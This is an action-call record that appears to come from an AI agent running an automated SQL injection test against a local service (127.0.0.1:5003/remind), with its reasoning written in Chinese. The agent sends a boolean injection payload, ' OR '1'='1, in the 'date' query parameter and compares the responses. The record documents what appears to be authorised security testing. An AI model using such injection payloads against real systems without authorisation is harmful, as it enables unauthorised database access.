# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 带 cookie 对 date 参数发送布尔差异 payload 完成最后一项测试

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, date=' OR '1'='1 若无差异且时间型省略，则 SQL 注入判 fail 并收口任务","directly_call_identifier":"sqli_remind_date_boolean","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"date=' OR '1'='1","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:5003/remind"},"human_readable_thought":"带 cookie 对 date 参数发送布尔差异 payload 完成最后一项测试","identifier":"sqli_remind_date_boolean","next_movements":[{"content":"对 /remind?date 发送布尔差异 payload（' OR '1'='1），对比与单引号基线响应差异","id":"sqli_remind_date","op":"doing"}]}
```

